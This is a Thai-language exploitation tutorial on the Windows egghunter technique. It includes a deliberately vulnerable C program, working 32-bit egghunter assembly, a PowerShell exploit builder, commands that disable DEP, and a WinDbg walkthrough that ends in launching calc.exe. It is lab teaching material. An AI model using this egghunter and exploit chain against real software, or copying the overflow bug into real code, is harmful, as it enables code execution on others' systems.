---
title: Egghunter
order: 60
draft: false
description: ที่ไม่พอวาง shellcode ทำยังไงดี ? ก็ส่ง shellcode ตัวจิ๋วไปตามหา shellcode ตัวจริงสิ
cover: /images/pwnbook/windows/stack-based/egghunter/cover.png
downloads:
  - name: win-egghunter.zip
    url: /downloads/pwnbook/windows/win-egghunter.zip
author:
  name: Vicxyle
  url: https://github.com/accuratelyzVicxyle
date: 2026-12-23
---

# บทนำ

ที่ผ่านมาเราโชคดีมาตลอดเลยครับ ที่ overflow ได้ยาวแค่ไหนก็ได้ อยากวาง shellcode กี่ bytes ก็วางได้

แต่ในโลกจริงเนี่ย หลายครั้งเราคุม `eip` ได้ก็จริง แต่ **ที่ที่เราเขียนได้มันมีอยู่นิดเดียว** ไม่พอวาง shellcode ด้วยซ้ำ

> 🤔 shellcode `WinExec("calc.exe")` ของเราใช้ 124 bytes แต่ถ้าเรามีที่ให้เขียนแค่ 56 bytes ล่ะ ?

แต่ข่าวดีคือ ข้อมูลที่เราส่งเข้าไปมันมักจะไม่ได้อยู่แค่ที่เดียวครับ โปรแกรมอาจจะอ่านทั้งไฟล์มาเก็บไว้บน Heap ก่อน แล้วค่อย copy บางส่วนลง Stack เพราะฉะนั้นแล้ว shellcode ตัวเต็มของเรา **อยู่ใน memory แน่ ๆ** แค่เราไม่รู้ว่ามันอยู่ตรงไหน

> [!TIP] 💡 แนวคิด
> เขียน shellcode ตัวจิ๋วที่ทำงานอย่างเดียว คือ **ไล่ค้นหา shellcode ตัวจริงใน memory** แล้วกระโดดไปหา \
> shellcode ตัวจิ๋วนี้เรียกว่า **`Egghunter`** ส่วนป้ายที่เราแปะไว้หน้า shellcode ตัวจริงให้มันตามหาเรียกว่า **`Egg`** ครับ

> [!NOTE]
> บทนี้เป็นโปรแกรม **32-bit** เหมือนบท [SEH Overwrite](/pwnbook/windows/stack-based/seh-overwrite/) นะครับ และ ต้องปิด `DEP` ให้โปรแกรมก่อนเหมือนกัน เพราะเรายังรัน shellcode บน Stack กันตรง ๆ อยู่

----
# โจทย์

```c {7-9,13,15,29,30}
// hunter.c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

// ของขวัญ: โปรแกรมจริง ๆ มักมี gadget นี้อยู่ใน DLL สักตัว
void gift() {
    __asm { jmp esp }
}

void greet(char *data, size_t size) {
    char name[64];
    if (size > 128) size = 128;     // "กันไว้แล้ว" (แต่ name มีแค่ 64)
    memcpy(name, data, size);
    printf("hello %.16s...\n", name);
}

int main(int argc, char **argv) {
    FILE *f;
    char *data;
    size_t size;

    setvbuf(stdout, NULL, _IONBF, 0);
    if (argc < 2 || !(f = fopen(argv[1], "rb"))) {
        puts("usage: hunter.exe <file>");
        return 1;
    }
    data = malloc(0x1000);
    size = fread(data, 1, 0x1000, f);   // ทั้งไฟล์อยู่บน Heap
    greet(data, size);
    return 0;
}
```

```bash title="x86 Native Tools Command Prompt"
cl /GS- /Od /Zi hunter.c /Fe:hunter.exe /link /DYNAMICBASE:NO /FIXED /NXCOMPAT:NO /DEBUG
```

```powershell title="PowerShell (Administrator)"
Set-ProcessMitigation -Name hunter.exe -Disable DEP
```

โปรแกรมอ่านไฟล์ทั้งไฟล์ (สูงสุด `0x1000` bytes) มาเก็บไว้บน Heap ก่อน แล้ว `greet()` ค่อย copy ลง `name[64]` โดยจำกัดไว้ที่ 128 bytes

คนเขียนตั้งใจจะกันไว้แล้วครับ แต่ดันใส่เลขผิด 555 เราเลยยัง overflow ได้อยู่ แค่ไม่เยอะ

```stack title="Stack ของ greet() และ ที่ที่เราเขียนได้"
* ebp-0x40 | name[64]
ebp | Saved ebp
! ebp+0x04 | Return Address | offset 68
+ ebp+0x08 | เหลืออีก 56 bytes | 128 - 72 = 56
---
| เขียนต่อไม่ได้แล้ว
```

เหลือที่หลัง `Return Address` แค่ **56 bytes** shellcode 124 bytes ของเรายัดไม่ลงแน่นอน

แต่อย่าลืมครับว่า **ทั้งไฟล์ยังนอนอยู่บน Heap** ครบทุก byte

# แผนการ

```flow title="แผนของเรา"
! Stack | Return Address → jmp esp | คุม eip
* Stack | Egghunter (50 bytes) | ไล่หา "w00tw00t" ไปทั้ง memory
+ Heap | "w00tw00t" + shellcode | เจอแล้วกระโดดมารันตรงนี้
```

1. เขียนทับ `Return Address` ด้วย `jmp esp` เพื่อให้มารันโค้ดที่วางไว้หลัง `Return Address`
2. ตรงนั้นเราวาง `Egghunter` ไว้ ซึ่งเล็กพอที่จะอยู่ใน 56 bytes
3. `Egghunter` ไล่ค้น memory ไปเรื่อย ๆ จนเจอ `Egg` ที่เราแปะไว้หน้า shellcode ตัวจริงบน Heap แล้วกระโดดไปรัน

> [!NOTE] ทำไม Egg ต้องซ้ำสองรอบ ?
> `Egg` ที่นิยมใช้กันคือคำว่า `w00t` ครับ แต่ตัว `Egghunter` เองก็ต้องมีคำว่า `w00t` อยู่ในตัวเพื่อเอาไว้เทียบ ถ้าหาแค่รอบเดียวมันจะเจอตัวเองก่อน 555 \
> เราเลยให้มันหา `w00tw00t` ที่ติดกันสองรอบ ซึ่งจะมีอยู่แค่หน้า shellcode ของเราเท่านั้น

# ปัญหาของการไล่อ่าน memory

ฟังดูง่ายใช่ไหมครับ แค่วน loop อ่าน memory ไปเรื่อย ๆ ตั้งแต่ address `0`

แต่ memory ส่วนใหญ่ของ Process มัน **ไม่ได้ถูก map ไว้** ถ้าเราไปอ่าน address ที่ไม่มีอยู่จริง โปรแกรมก็จะพังด้วย `Access Violation` ทันที

เพราะฉะนั้นแล้ว `Egghunter` ต้องมีวิธี **เช็คก่อนว่า address นี้อ่านได้ไหม** โดยที่ตัวเองไม่พังครับ

ทริคที่ใช้กันคือ **ยืมมือ `Kernel` ให้เช็คให้** เราเรียก syscall สักตัวที่รับ pointer แล้วส่ง address ที่อยากเช็คเข้าไป ถ้า address นั้นอ่านไม่ได้ `Kernel` จะไม่พังครับ แต่จะ return error `0xC0000005` (`STATUS_ACCESS_VIOLATION`) กลับมาให้เราเฉย ๆ

syscall ที่นิยมใช้คือ `NtAccessCheckAndAuditAlarm` เพราะเรียกง่าย และ ไม่มีผลข้างเคียงอะไร

```text title="WinDbg"
0:000> u ntdll!NtAccessCheckAndAuditAlarm L4
ntdll!NtAccessCheckAndAuditAlarm:
773e42f0 b829000000      mov     eax,29h
773e42f5 ba70744077      mov     edx,offset ntdll!Wow64SystemServiceCall (77407470)
773e42fa ffd2            call    edx
773e42fc c22c00          ret     2Ch
```

> [!WARNING] เลข syscall เปลี่ยนตาม version
> จำที่เราคุยกันในบท [Windows Process Internals](/pwnbook/windows/fundamental/windows-process-internals/) ได้ไหมครับ ว่าเลข syscall ของ Windows ไม่คงที่ \
> บนเครื่องผม (Windows Server 2022) เลขของ `NtAccessCheckAndAuditAlarm` คือ `0x29` ถ้าเครื่องคุณเป็น version อื่นให้เช็คด้วยคำสั่งข้างบนก่อนนะครับ `Egghunter` เลยเป็น shellcode ที่ต้องแก้ให้ตรงกับเป้าหมายเสมอ

# Egghunter

```asm title="egghunter.asm"
; egghunter.asm - หา "w00tw00t" ใน memory แล้วกระโดดไปรันโค้ดที่อยู่ต่อท้าย (x86 บน Windows 64-bit)
bits 32

start:
    xor  edx, edx               ; เริ่มหาจาก address 0
next_page:
    or   dx, 0x0fff             ; ข้ามไปท้าย page (page ละ 0x1000)
next_addr:
    inc  edx                    ; address ถัดไป
    xor  ebx, ebx
    push ebx
    push ebx
    push edx                    ; address ที่อยากเช็ค
    push ebx
    push ebx
    push ebx
    push 0x29                   ; เลข syscall ของ NtAccessCheckAndAuditAlarm
    pop  eax
    mov  bl, 0xc0
    call dword [fs:ebx]         ; fs:[0xc0] = ทางเข้า syscall ของ Process 32-bit
    add  esp, 0x0c
    pop  edx
    add  esp, 0x08
    cmp  al, 0x05               ; 0xC0000005 = อ่าน address นี้ไม่ได้
    je   next_page              ; อ่านไม่ได้ -> ข้ามทั้ง page
    mov  eax, 0x74303077        ; "w00t"
    mov  edi, edx
    scasd                       ; [edi] == "w00t" ไหม ? (edi += 4)
    jne  next_addr
    scasd                       ; ต้องเจอ 2 ครั้งติดกัน
    jne  next_addr
    jmp  edi                    ; เจอแล้ว! กระโดดไปหลัง egg
```

```bash
$ nasm -f bin egghunter.asm -o egghunter.bin
$ wc -c egghunter.bin
50 egghunter.bin
```

**50 bytes** ครับ ลงใน 56 bytes ของเราได้พอดีเลย ^^ มาไล่ดูกันทีละส่วน

- **ข้ามทีละ page** memory ถูกแบ่งเป็น page ละ `0x1000` bytes และ Permission จะเหมือนกันทั้ง page ถ้า address นึงอ่านไม่ได้ ทั้ง page นั้นก็อ่านไม่ได้ `or dx, 0xfff` แล้ว `inc edx` เลยพาเราข้ามไปต้น page ถัดไปได้เลย ไม่ต้องเช็คทีละ byte
- **เรียก syscall** โปรแกรม 32-bit ที่รันบน Windows 64-bit จะเรียก syscall ผ่าน pointer ที่เก็บไว้ที่ `fs:[0xc0]` ครับ เราเลย `call` ไปที่นั่นตรง ๆ พร้อมกับเลข `0x29` ใน `eax`
- **เช็คผล** ถ้า `al == 5` (byte ล่างสุดของ `0xC0000005`) แปลว่าอ่านไม่ได้ ก็ข้ามไป page ถัดไป
- **เทียบ Egg** `scasd` จะเทียบ `eax` กับ 4 bytes ที่ `edi` ชี้อยู่ แล้วเลื่อน `edi` ไปอีก 4 ให้เลย เราเรียกสองครั้งเพื่อหา `w00t` ที่ติดกัน พอเจอครบ `edi` ก็จะชี้ไปที่ shellcode พอดี

> [!NOTE]
> `Egghunter` ตัวดั้งเดิมที่เขียนโดย [skape](http://www.hick.org/code/skape/papers/egghunt-shellcode.pdf) ใช้ `int 0x2e` เรียก syscall และ มีขนาดแค่ 32 bytes ครับ แต่วิธีนั้นใช้ไม่ได้กับโปรแกรม 32-bit ที่รันบน Windows 64-bit แล้ว เลยต้องเปลี่ยนมาเรียกผ่าน `fs:[0xc0]` แทน

# Exploit

```powershell title="exploit.ps1"
function p32([UInt32]$v) { [BitConverter]::GetBytes($v) }

$egghunter = [IO.File]::ReadAllBytes("C:\pwn\egghunter.bin")     # 50 bytes
$shellcode = [IO.File]::ReadAllBytes("C:\pwn\shellcode32.bin")   # 124 bytes
$egg       = [Text.Encoding]::ASCII.GetBytes("w00tw00t")

# [1] 128 bytes แรก: ส่วนที่ถูก copy ลง Stack
$payload  = [byte[]](,0x41 * 68)        # padding ไปจนถึง Return Address
$payload += p32 0x00401003              # jmp esp
$payload += $egghunter                  # esp ชี้มาตรงนี้พอดี
$payload += [byte[]](,0x90 * (128 - $payload.Length))

# [2] ส่วนที่เหลือ: ไม่ถูก copy ลง Stack แต่ยังอยู่บน Heap
$payload += [byte[]](,0x42 * 200)       # อะไรก็ได้
$payload += $egg + $shellcode

[IO.File]::WriteAllBytes("C:\pwn\hunter.bin", [byte[]]$payload)
```

`shellcode32.bin` ก็คือตัวเดียวกับที่ใช้ในบท `SEH Overwrite` เลยครับ

```payload word=4 title="ไฟล์ hunter.bin (128 bytes แรกถูก copy ลง Stack ที่เหลืออยู่แค่บน Heap)"
mark: 128 = จากตรงนี้ไปอยู่แค่บน Heap
"A" * 68 | padding #dim
p32(0x00401003) | `jmp esp` #red
egghunter[50] | วิ่งบน Stack #gold
"\x90" * 6 | nop
"B" * 200 | ส่วนใหญ่อยู่แค่บน Heap #dim
"w00tw00t" | Egg #green
shellcode[124] | shellcode ตัวจริง #green
```

# ดูของจริง

ผมวาง breakpoint ไว้ที่ `jmp esp` ของเรา (`bp 00401003`) แล้วดูกันครับ

![stack](/images/pwnbook/windows/stack-based/egghunter/egg-stack.png "ตอนที่กำลังจะ `jmp esp`")

- `u esp L4` → `esp` ชี้ไปที่ `Egghunter` ของเราพอดี (`xor edx,edx` / `or dx,0FFFh` / `inc edx`)
- `s -a 0 L?80000000 "w00tw00t"` คือการสั่งให้ `WinDbg` ค้นหา string ใน memory ซึ่งมันเจอ `Egg` ของเราอยู่ที่ `0x007cb130` บน Heap

address ของ Heap จะเปลี่ยนทุกครั้งที่รันครับ เราเลยเดาไม่ได้ แต่ `Egghunter` ไม่สนใจเรื่องนั้นเลย เพราะมันหาเอาเอง

ทีนี้ผมวาง breakpoint ไว้หลัง `Egg` (`+8`) แล้วปล่อยให้ `Egghunter` ทำงาน

![found](/images/pwnbook/windows/stack-based/egghunter/egg-found.png "`Egghunter` เจอ Egg แล้วกระโดดมาที่ shellcode")

`Breakpoint 1 hit` ครับ! `eip` มาอยู่ที่ shellcode ตัวจริงบน Heap แล้ว (`mov eax, fs:[30h]` คือบรรทัดแรกของ shellcode ที่ไปหา `PEB`) และ `eax` ก็ยังค้างค่า `0x74303077` หรือ `w00t` อยู่เลย

> [!WARNING] `Access violation` เต็มจอเลย ?
> ไม่ต้องตกใจครับ ทุกครั้งที่ `Egghunter` ไปเช็ค page ที่อ่านไม่ได้ Windows จะเกิด exception ขึ้นมาข้างในแล้วจัดการเองจนจบ แต่ `WinDbg` เห็นทุกอันเลยรายงานให้เราดูหมด \
> ปกติมันจะหยุดทุกครั้งที่เจอด้วย ถ้าไม่อยากกด `g` เป็นพันรอบ ให้พิมพ์ `sxd av` ก่อนครับ เป็นการบอกว่า "เจอ `Access Violation` รอบแรกไม่ต้องหยุด"

![calc](/images/pwnbook/windows/stack-based/egghunter/egg-calc.png "ที่แค่ 56 bytes ก็เด้ง calc ได้")

`calc.exe` เด้งขึ้นมาแล้วครับ ทั้ง ๆ ที่เรามีที่ให้เขียนบน Stack แค่ 56 bytes เอง ^^

# ข้อควรระวัง

- **ช้า** `Egghunter` ต้องไล่ไปทีละ page ถ้า `Egg` อยู่ไกล อาจจะใช้เวลาหลายวินาที และ ระหว่างนั้น CPU จะวิ่งเต็มที่
- **ต้องรันได้ทั้งสองที่** ทั้งตรงที่ `Egghunter` อยู่ และ ตรงที่ shellcode อยู่ต้อง execute ได้ ถ้า `DEP` เปิดอยู่ก็ต้องใช้ `ROP` ไปเรียก `VirtualProtect` ก่อนเหมือนในบท [ROP + VirtualProtect](/pwnbook/windows/stack-based/rop-virtualprotect/)
- **Egg ต้องไม่โดนแก้** ถ้าโปรแกรมแปลงข้อมูลของเราก่อนเก็บ (เช่น แปลงเป็นตัวพิมพ์ใหญ่ หรือ Unicode) `Egg` ก็จะไม่ตรง แล้ว `Egghunter` จะหาไปเรื่อย ๆ จนโปรแกรมพัง
- **ผูกกับ version** เพราะเลข syscall เปลี่ยนตาม version ของ Windows อย่างที่บอกไปข้างบน

ไฟล์ทั้งหมดอยู่ใน `win-egghunter.zip` ด้านบนนะครับ

ประมาณนี้ครับ!
